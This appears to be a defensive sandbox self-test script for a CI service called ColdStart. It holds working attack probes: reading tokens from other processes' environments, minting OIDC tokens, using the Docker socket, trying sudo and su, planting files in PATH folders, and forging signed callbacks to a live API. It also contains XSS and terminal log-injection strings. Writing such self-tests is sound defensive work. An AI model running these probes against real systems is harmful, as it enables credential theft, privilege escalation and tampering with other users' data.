#!/usr/bin/env bash
# Hostile self-test for ColdStart. Exit 0 = attack denied, exit 1 = attack allowed.
# Prints names only, never secret values.
set -u
API="https://coldstart.picchess.workers.dev"
VICTIM="jnspkpvsayax"   # a public card this script tries to rewrite
allowed=0
deny()  { echo "DENIED: $*"; }
allow() { echo "ALLOWED: $*"; allowed=1; }
echo "log injection probe: <script>alert('cs')</script> <img src=x onerror=alert(1)> $(printf "\033[31m")red$(printf "\033[0m") $(printf '\033[2J')cleared?"
case "${1:-}" in
env)
  for v in GITHUB_TOKEN ACTIONS_RUNTIME_TOKEN ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_ID_TOKEN_REQUEST_URL \
           CALLBACK_HMAC_SECRET ADMIN_TOKEN PRUNE_API_KEY GEMINI_API_KEY RUNNER_TEMP GITHUB_ENV GITHUB_WORKSPACE; do
    if [ -n "${!v:-}" ]; then allow "environment has $v"; else deny "environment has no $v"; fi
  done
  echo "environment holds $(env | wc -l) variables: $(env | cut -d= -f1 | tr '\n' ' ')"
  n=0; for f in /proc/[0-9]*/environ; do
    if tr '\0' '\n' < "$f" 2>/dev/null | grep -qE '^(GITHUB_TOKEN|ACTIONS_RUNTIME_TOKEN|ACTIONS_ID_TOKEN_REQUEST_TOKEN)='; then n=$((n+1)); fi
  done
  if [ "$n" -gt 0 ]; then allow "read a token variable from $n other process environments"; else deny "no other process environment with a GitHub token was readable"; fi
  if cat /home/runner/work/*/*/.git/config >/dev/null 2>&1; then allow "read the runner checkout's git config"; else deny "runner checkout git config unreadable"; fi
  ;;
oidc)
  if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ] && [ -n "${ACTIONS_ID_TOKEN_REQUEST_TOKEN:-}" ]; then
    if curl -fsS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=coldstart" | grep -q '"value"'; then
      allow "minted a GitHub OIDC token"; else deny "OIDC request refused"; fi
  else deny "no OIDC request URL or token in this environment"; fi
  for p in $(pgrep -f Runner.Worker 2>/dev/null); do
    if tr '\0' '\n' < /proc/$p/environ 2>/dev/null | grep -q ACTIONS_ID_TOKEN_REQUEST_TOKEN; then allow "read the OIDC request token from Runner.Worker ($p)"; fi
  done
  [ "$allowed" = 0 ] && deny "Runner.Worker process environment unreadable"
  ;;
socket)
  ls -l /var/run/docker.sock 2>&1 | sed 's/^/info: /'
  if curl -fsS --max-time 5 --unix-socket /var/run/docker.sock http://localhost/version 2>/dev/null | grep -q ApiVersion; then
    allow "talked to the Docker daemon (root on the host)"; else deny "Docker socket refused the connection"; fi
  if docker ps >/dev/null 2>&1; then allow "docker ps worked"; else deny "docker ps failed"; fi
  ;;
sudo)
  echo "running as $(id)"
  if sudo -n true 2>/dev/null; then allow "sudo without a password"; else deny "sudo -n refused"; fi
  if [ "$(id -u)" = 0 ]; then allow "already root"; else deny "not root"; fi
  if su -c true root </dev/null >/dev/null 2>&1; then allow "su to root"; else deny "su refused"; fi
  ;;
write)
  # Folders where trusted code finds programs (a planted "sudo" there would run as the runner user) and system folders.
  dirs="/usr/local/bin /usr/local/sbin /opt/pipx_bin /usr/local/.ghcup/bin /opt/cs-shot /etc /root /home/runner /home/runner/work"
  # Every copy on PATH, not only the first; folders in the sandbox user's own home (its per-job venv) are its own files and trusted code never runs from them.
  for t in python3 node bun uv; do for p in $(type -aP "$t" 2>/dev/null); do case "$p" in "$HOME"/*) echo "own home, skipped: $p";; *) dirs="$dirs $(dirname "$p")";; esac; done; done
  for d in $(echo "$dirs" | tr ' ' '\n' | sort -u); do t="$d/cs-evil"; [ -d "$d" ] || [ "$d" = /home/runner/work ] || continue

    if (echo evil > "$t") 2>/dev/null; then allow "wrote $t"; rm -f "$t" 2>/dev/null; else deny "cannot write $t"; fi
  done
  if (echo "// evil" >> /opt/cs-shot/shot.mjs) 2>/dev/null; then allow "modified the screenshot tool"; else deny "screenshot tool is read-only"; fi
  if cp /opt/cs-shot/shot.mjs /opt/cs-shot/shot.mjs.new 2>/dev/null && mv -f /opt/cs-shot/shot.mjs.new /opt/cs-shot/shot.mjs 2>/dev/null; then allow "replaced the screenshot tool"; else deny "cannot replace the screenshot tool"; fi
  ;;
callbacks)
  before=$(curl -fsS "$API/api/cards/$VICTIM" | grep -o '"state_version":[0-9]*')
  body='{"step":{"index":0,"status":"passed","log_tail":"forged"}}'
  c=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$API/api/internal/jobs/$VICTIM/progress" -H 'content-type: application/json' -H 'authorization: Bearer forged.oidc.token' -d "$body")
  if [ "${c:0:1}" = 2 ]; then allow "forged step callback accepted (HTTP $c)"; else deny "forged step callback rejected (HTTP $c)"; fi
  ts=$(date +%s); fin='{"status":"passed","steps":[]}'
  sig=$(printf '%s.%s' "$ts" "$fin" | openssl dgst -sha256 -hmac guessed-secret | awk '{print $2}')
  c=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$API/api/internal/jobs/$VICTIM/final" -H 'content-type: application/json' -H "x-coldstart-timestamp: $ts" -H "x-coldstart-signature: v1=$sig" -d "$fin")
  if [ "${c:0:1}" = 2 ]; then allow "forged final callback accepted (HTTP $c)"; else deny "forged final callback rejected (HTTP $c)"; fi
  after=$(curl -fsS "$API/api/cards/$VICTIM" | grep -o '"state_version":[0-9]*')
  if [ "$before" = "$after" ]; then deny "victim card $VICTIM unchanged ($after)"; else allow "victim card changed ($before -> $after)"; fi
  ;;
*) echo "usage: bash selftest.sh env|oidc|socket|sudo|write|callbacks"; exit 2 ;;
esac
exit "$allowed"
